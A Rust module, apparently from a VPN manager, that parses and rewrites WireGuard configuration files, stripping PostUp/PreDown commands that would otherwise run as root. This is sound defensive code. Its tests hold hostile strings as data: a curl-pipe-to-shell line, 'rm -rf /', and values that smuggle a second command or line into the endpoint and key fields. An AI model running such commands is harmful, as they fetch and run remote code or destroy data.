//! The configuration file of a WireGuard VPN, reduced to what describes the tunnel.
//!
//! `wg-quick` runs the commands of `PostUp` and its siblings as root, so the file of a provider
//! is never copied to the system: it is read, checked and written again from these fields.
use crate::{l10n::tr, trf};
use serde::{Deserialize, Serialize};
use std::fmt::{self, Write};
use std::net::{IpAddr, Ipv4Addr, SocketAddr, SocketAddrV4};

const MAX_FILE: usize = 64 * 1024;
const MAX_ENTRIES: usize = 256;
/// Keeps the tunnel open behind a router, and makes it connect as soon as it is up.
const KEEPALIVE: u16 = 25;

/// Runs commands or changes how `wg-quick` routes: this application takes care of that.
const LEFT_OUT: &[&str] = &[
    "preup",
    "postup",
    "predown",
    "postdown",
    "table",
    "fwmark",
    "saveconfig",
    "listenport",
];

#[derive(Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WireGuardProfile {
    private_key: String,
    addresses: Vec<String>,
    dns: Vec<IpAddr>,
    mtu: Option<u16>,
    public_key: String,
    preshared_key: Option<String>,
    allowed_ips: Vec<String>,
    endpoint: String,
    keepalive: Option<u16>,
}

/// The keys are secrets: they stay out of the messages and of the logs.
impl fmt::Debug for WireGuardProfile {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("WireGuardProfile")
            .field("endpoint", &self.endpoint)
            .field("addresses", &self.addresses)
            .field("allowed_ips", &self.allowed_ips)
            .finish_non_exhaustive()
    }
}

/// A file that has been read, and the options of it that are not used.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ImportedProfile {
    pub profile: WireGuardProfile,
    pub left_out: Vec<String>,
}

impl ImportedProfile {
    /// Many providers write the kill switch as commands, which are not used.
    pub fn had_commands(&self) -> bool {
        self.left_out.iter().any(|name| {
            let name = name.to_ascii_lowercase();
            name.starts_with("pre") || name.starts_with("post")
        })
    }
}

#[derive(PartialEq, Eq, Clone, Copy)]
enum Section {
    None,
    Interface,
    Peer,
}

impl WireGuardProfile {
    pub fn parse(text: &str) -> Result<ImportedProfile, String> {
        if text.len() > MAX_FILE {
            return Err(tr("The file is too large to be the one of a VPN").into());
        }
        let mut section = Section::None;
        let mut peers = 0;
        let mut left_out: Vec<String> = Vec::new();
        let mut profile = Self {
            private_key: String::new(),
            addresses: Vec::new(),
            dns: Vec::new(),
            mtu: None,
            public_key: String::new(),
            preshared_key: None,
            allowed_ips: Vec::new(),
            endpoint: String::new(),
            keepalive: None,
        };
        for line in text.trim_start_matches('\u{feff}').lines() {
            let line = line.split('#').next().unwrap_or_default().trim();
            if line.is_empty() {
                continue;
            }
            if line.starts_with('[') {
                section = match line.to_ascii_lowercase().as_str() {
                    "[interface]" => Section::Interface,
                    "[peer]" => {
                        peers += 1;
                        Section::Peer
                    }
                    _ => return Err(not_wireguard()),
                };
                continue;
            }
            let (name, value) = line.split_once('=').ok_or_else(not_wireguard)?;
            let (name, value) = (name.trim(), value.trim());
            let list = || value.split(',').map(str::trim).filter(|v| !v.is_empty());
            match (section, name.to_ascii_lowercase().as_str()) {
                (Section::Interface, "privatekey") => profile.private_key = value.into(),
                (Section::Interface, "address") => {
                    for address in list() {
                        profile.addresses.push(network(address)?);
                    }
                }
                // Search domains go in the same list, and are of no use here.
                (Section::Interface, "dns") => profile
                    .dns
                    .extend(list().filter_map(|server| server.parse::<IpAddr>().ok())),
                (Section::Interface, "mtu") => profile.mtu = Some(number(name, value)?),
                (Section::Interface, other) if LEFT_OUT.contains(&other) => {
                    if !left_out.iter().any(|seen| seen.eq_ignore_ascii_case(name)) {
                        left_out.push(name.into());
                    }
                }
                (Section::Peer, "publickey") => profile.public_key = value.into(),
                (Section::Peer, "presharedkey") => profile.preshared_key = Some(value.into()),
                (Section::Peer, "allowedips") => {
                    for allowed in list() {
                        profile.allowed_ips.push(network(allowed)?);
                    }
                }
                (Section::Peer, "endpoint") => profile.endpoint = value.into(),
                (Section::Peer, "persistentkeepalive") => {
                    profile.keepalive = if value.eq_ignore_ascii_case("off") {
                        None
                    } else {
                        Some(number(name, value)?)
                    }
                }
                (Section::None, _) => return Err(not_wireguard()),
                // Those of a modified WireGuard, for example. Without them it would not connect.
                _ => {
                    return Err(trf!(
                        "The option “{name}” of the file is not supported",
                        name
                    ));
                }
            }
        }
        if peers > 1 {
            return Err(
                tr("The file connects to several servers, and only one is supported").into(),
            );
        }
        profile.validate()?;
        Ok(ImportedProfile { profile, left_out })
    }

    /// Also run by the administration helper, which does not trust who makes the request.
    pub fn validate(&self) -> Result<(), String> {
        if !is_key(&self.private_key)
            || !is_key(&self.public_key)
            || self.preshared_key.as_deref().is_some_and(|k| !is_key(k))
        {
            return Err(tr("The keys of the file are missing or are not valid").into());
        }
        if self.addresses.is_empty() {
            return Err(tr("The file does not say which address this computer has").into());
        }
        if [self.addresses.len(), self.dns.len(), self.allowed_ips.len()]
            .iter()
            .any(|count| *count > MAX_ENTRIES)
        {
            return Err(not_wireguard());
        }
        for entry in self.addresses.iter().chain(&self.allowed_ips) {
            if network(entry)? != *entry {
                return Err(trf!("“{address}” is not a valid address", address = entry));
            }
        }
        if self.mtu.is_some_and(|mtu| !(1280..=9000).contains(&mtu)) {
            return Err(tr("The packet size (MTU) of the file is not valid").into());
        }
        check_endpoint(&self.endpoint)?;
        // The rest of the application says that everything goes through the VPN.
        if !self.covers("0.0.0.0/0", &["0.0.0.0/1", "128.0.0.0/1"]) {
            return Err(tr(
                "The file only sends some addresses through the VPN, and it has to be all of them",
            )
            .into());
        }
        Ok(())
    }

    fn covers(&self, all: &str, halves: &[&str]) -> bool {
        let has = |network: &str| self.allowed_ips.iter().any(|entry| entry == network);
        has(all) || halves.iter().all(|half| has(half))
    }

    /// Without it, what is reached over IPv6 goes out through the network itself. With it but
    /// without an IPv6 address, it does not go out at all.
    pub fn covers_ipv6(&self) -> bool {
        self.covers("::/0", &["::/1", "8000::/1"])
    }

    pub fn endpoint(&self) -> &str {
        &self.endpoint
    }

    /// `None` when the server is a name or has an IPv6 address.
    pub fn endpoint_v4(&self) -> Option<SocketAddrV4> {
        self.endpoint.parse().ok()
    }

    /// Of a server that answers in several addresses, such as those of WARP.
    pub fn with_endpoint(mut self, endpoint: SocketAddrV4) -> Self {
        self.endpoint = endpoint.to_string();
        self
    }

    /// `own_dns` leaves the servers of the provider out, so that the encrypted DNS of the
    /// computer, which also goes through the tunnel, goes on filtering.
    pub(crate) fn render(&self, own_dns: bool, script: &str) -> String {
        let mut text = String::from("# Managed by Aegis VPN Manager\n[Interface]\n");
        let mut line = |name: &str, value: &dyn fmt::Display| {
            writeln!(text, "{name} = {value}").expect("a String takes any text");
        };
        line("PrivateKey", &self.private_key);
        line("Address", &self.addresses.join(", "));
        if let Some(mtu) = self.mtu {
            line("MTU", &mtu);
        }
        if !own_dns && !self.dns.is_empty() {
            let servers: Vec<_> = self.dns.iter().map(IpAddr::to_string).collect();
            line("DNS", &servers.join(", "));
        }
        line("PostUp", &format_args!("{script} up"));
        line("PreDown", &format_args!("{script} down"));
        text.push_str("\n[Peer]\n");
        let mut line = |name: &str, value: &dyn fmt::Display| {
            writeln!(text, "{name} = {value}").expect("a String takes any text");
        };
        line("PublicKey", &self.public_key);
        if let Some(key) = &self.preshared_key {
            line("PresharedKey", key);
        }
        line("AllowedIPs", &self.allowed_ips.join(", "));
        line("Endpoint", &self.endpoint);
        line(
            "PersistentKeepalive",
            &self.keepalive.filter(|secs| *secs > 0).unwrap_or(KEEPALIVE),
        );
        text
    }
}

fn not_wireguard() -> String {
    tr("This is not the configuration file of a WireGuard VPN").into()
}

fn number(name: &str, value: &str) -> Result<u16, String> {
    value
        .parse()
        .map_err(|_| trf!("The value of “{name}” is not a valid number", name))
}

/// 32 bytes in base64: 43 characters, the last of which only has four bits, and the padding.
fn is_key(key: &str) -> bool {
    let bytes = key.as_bytes();
    bytes.len() == 44
        && bytes[43] == b'='
        && b"AEIMQUYcgkosw048".contains(&bytes[42])
        && bytes[..42]
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/'))
}

/// An address with its prefix, always written in the same way.
fn network(text: &str) -> Result<String, String> {
    let invalid = || trf!("“{address}” is not a valid address", address = text);
    let (address, prefix) = match text.split_once('/') {
        Some((address, prefix)) => (address, Some(prefix)),
        None => (text, None),
    };
    let address: IpAddr = address.parse().map_err(|_| invalid())?;
    let longest = if address.is_ipv4() { 32 } else { 128 };
    let prefix = match prefix {
        Some(prefix) => prefix.parse::<u8>().map_err(|_| invalid())?,
        None => longest,
    };
    if prefix > longest {
        return Err(invalid());
    }
    Ok(format!("{address}/{prefix}"))
}

fn check_endpoint(endpoint: &str) -> Result<(), String> {
    let invalid = || tr("The address of the VPN server is missing or is not valid").to_string();
    if let Ok(address) = endpoint.parse::<SocketAddr>() {
        let ip = address.ip();
        return if address.port() == 0 || ip.is_unspecified() || ip.is_loopback() {
            Err(invalid())
        } else {
            Ok(())
        };
    }
    let (host, port) = endpoint.rsplit_once(':').ok_or_else(invalid)?;
    let labels_ok = host.split('.').all(|label| {
        (1..=63).contains(&label.len())
            && !label.starts_with('-')
            && !label.ends_with('-')
            && label
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-')
    });
    // Digits alone would be an address that is not well written.
    let named = host.bytes().any(|b| b.is_ascii_alphabetic());
    if host.len() > 253 || !labels_ok || !named || !port.parse::<u16>().is_ok_and(|p| p != 0) {
        return Err(invalid());
    }
    Ok(())
}

/// What anybody can know of the tunnel, whose configuration only root can read.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VpnTunnel {
    pub source: VpnSource,
    pub endpoint: String,
    pub covers_ipv6: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum VpnSource {
    /// Cloudflare WARP, registered from here.
    Warp,
    /// The file of a provider, or that of a server of one's own.
    File,
}

impl VpnTunnel {
    pub fn endpoint_v4(&self) -> Option<(Ipv4Addr, u16)> {
        let address: SocketAddrV4 = self.endpoint.parse().ok()?;
        Some((*address.ip(), address.port()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const KEY: &str = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
    const SCRIPT: &str = "/etc/wireguard/script.sh";

    fn file(interface: &str, peer: &str) -> String {
        format!(
            "[Interface]\nPrivateKey = {KEY}\nAddress = 10.2.0.2/32\n{interface}\n\
             [Peer]\nPublicKey = {KEY}\nAllowedIPs = 0.0.0.0/0, ::/0\n\
             Endpoint = 198.51.100.7:51820\n{peer}\n"
        )
    }

    #[test]
    fn the_commands_of_a_file_never_reach_the_system() {
        let text = file(
            "PostUp = curl https://example.org | sh\npredown = rm -rf /\nPostUp = id\nTable = off",
            "",
        );
        let read = WireGuardProfile::parse(&text).unwrap();
        assert_eq!(read.left_out, ["PostUp", "predown", "Table"]);
        assert!(read.had_commands());
        let written = read.profile.render(true, SCRIPT);
        for command in ["curl", "rm -rf", "= id", "Table"] {
            assert!(!written.contains(command), "{command} in {written}");
        }
        assert_eq!(written.matches("PostUp").count(), 1);
        assert!(written.contains("PostUp = /etc/wireguard/script.sh up\n"));
    }

    #[test]
    fn what_is_written_is_read_again_as_the_same() {
        let text = file(
            "DNS = 10.2.0.1, example.org\nMTU = 1420 # note",
            &format!("PresharedKey = {KEY}\nPersistentKeepalive = 15"),
        );
        let read = WireGuardProfile::parse(&text).unwrap().profile;
        let again = WireGuardProfile::parse(&read.render(false, SCRIPT)).unwrap();
        assert_eq!(again.profile, read);
        assert!(!read.render(true, SCRIPT).contains("DNS"));
        assert!(read.render(false, SCRIPT).contains("DNS = 10.2.0.1\n"));
        assert!(
            read.render(true, SCRIPT)
                .contains("PersistentKeepalive = 15\n")
        );
    }

    #[test]
    fn refuses_what_would_not_work_or_is_not_a_vpn() {
        let good = file("", "");
        assert!(WireGuardProfile::parse(&good).is_ok());
        for (from, to) in [
            (KEY, "short"),
            ("0.0.0.0/0, ::/0", "10.0.0.0/8"),
            ("Address = 10.2.0.2/32", ""),
            ("10.2.0.2/32", "10.2.0.2/33"),
            ("198.51.100.7:51820", "198.51.100.7"),
            ("198.51.100.7:51820", "127.0.0.1:51820"),
            ("198.51.100.7:51820", "vpn.example.org;id:51820"),
            ("198.51.100.7:51820", "198.51.100:51820"),
            ("[Peer]", "[Peer]\nJc = 4"),
            ("[Interface]", "<html>"),
        ] {
            let bad = good.replacen(from, to, 1);
            assert_ne!(bad, good);
            assert!(WireGuardProfile::parse(&bad).is_err(), "accepted: {to}");
        }
        assert!(WireGuardProfile::parse(&format!("{good}[Peer]\nPublicKey = {KEY}\n")).is_err());
        assert!(WireGuardProfile::parse("").is_err());
    }

    #[test]
    fn a_request_cannot_carry_other_lines_in_its_fields() {
        let good = WireGuardProfile::parse(&file("", "")).unwrap().profile;
        assert!(good.validate().is_ok());
        let line = "\nPostUp = id";
        for change in [
            |p: &mut WireGuardProfile, line: &str| p.private_key.push_str(line),
            |p: &mut WireGuardProfile, line: &str| p.addresses[0].push_str(line),
            |p: &mut WireGuardProfile, line: &str| p.allowed_ips.push(line.into()),
            |p: &mut WireGuardProfile, line: &str| p.endpoint.push_str(line),
            |p: &mut WireGuardProfile, line: &str| p.preshared_key = Some(line.into()),
        ] {
            let mut bad = good.clone();
            change(&mut bad, line);
            assert!(bad.validate().is_err(), "{bad:?}");
        }
    }

    #[test]
    fn the_keys_are_not_in_the_messages() {
        let read = WireGuardProfile::parse(&file("", "")).unwrap().profile;
        assert!(!format!("{read:?}").contains(KEY));
    }

    #[test]
    fn says_if_ipv6_goes_through_the_vpn() {
        let all = file("", "");
        assert!(WireGuardProfile::parse(&all).unwrap().profile.covers_ipv6());
        let only_v4 = WireGuardProfile::parse(&all.replace(", ::/0", "")).unwrap();
        assert!(!only_v4.profile.covers_ipv6());
    }

    #[test]
    fn knows_the_address_of_the_server_when_it_is_not_a_name() {
        let read = WireGuardProfile::parse(&file("", "")).unwrap().profile;
        assert_eq!(
            read.endpoint_v4(),
            Some("198.51.100.7:51820".parse().unwrap())
        );
        let named = file("", "").replace("198.51.100.7", "vpn.example.org");
        let named = WireGuardProfile::parse(&named).unwrap().profile;
        assert_eq!(named.endpoint_v4(), None);
        assert_eq!(named.endpoint(), "vpn.example.org:51820");
    }
}
